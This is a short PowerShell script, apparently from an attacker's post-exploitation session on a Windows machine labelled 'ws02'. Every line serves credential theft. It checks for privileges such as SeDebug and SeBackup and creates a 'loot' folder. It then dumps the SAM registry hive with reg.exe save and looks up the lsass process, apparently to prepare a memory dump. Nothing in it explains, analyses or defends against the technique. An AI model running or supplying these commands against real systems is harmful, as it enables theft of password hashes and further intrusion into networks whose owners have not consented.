$ErrorActionPreference='Continue'
whoami
whoami /priv 2>&1 | Select-String -Pattern 'SeDebug|SeBackup|SeRestore|SeImpersonate|SeTcb'
$d='C:\Temp\loot\ws02\hives'; New-Item -ItemType Directory -Force $d | Out-Null
try { Set-Content -Path "$d\t.txt" -Value hi; "WRITE=" + (Get-Content "$d\t.txt") } catch { "WRERR $($_.Exception.Message)" }
& cmd.exe /c "reg.exe save HKLM\SAM $d\SAM2.hiv /y" 2>&1 | Out-String
"LEN=" + (Get-Item "$d\SAM2.hiv" -EA 0).Length
$p=(Get-Process lsass).Id; "PID=$p"
try { $h=(Get-Process -Id $p); "HANDLES=" + $h.Handles } catch { "GPERR $($_.Exception.Message)" }
